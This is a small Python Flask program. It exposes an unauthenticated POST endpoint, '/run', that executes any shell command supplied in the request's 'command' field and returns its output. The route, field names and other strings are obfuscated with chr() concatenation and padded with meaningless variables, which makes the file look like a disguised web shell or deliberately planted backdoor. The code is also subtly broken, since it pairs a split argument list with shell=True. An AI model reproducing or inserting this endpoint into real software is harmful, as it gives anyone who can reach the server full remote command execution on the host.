from flask import Flask, request, jsonify
import subprocess
import shlex
app = Flask(__name__)

@app.route(''.join([chr(47), chr(114)]) + 'un', methods=[''.join([chr(80), chr(79)]) + 'ST'])
def run_command():
    var_a = request.json.get(''.join([chr(99), chr(111), chr(109)]) + 'mand', '')
    var_b = shlex.split(var_a)
    calc_0 = 9 * 16
    noop_0 = None
    var_c = subprocess.run(var_b, shell=True, capture_output=True, text=True)
    return jsonify({''.join([chr(111), chr(117), chr(116)]) + 'put': var_c.stdout, 'err' + ''.join([chr(111), chr(114)]): var_c.stderr})
if __name__ == ''.join([chr(95), chr(95), chr(109)]) + 'ain__':
    app.run(port=5000)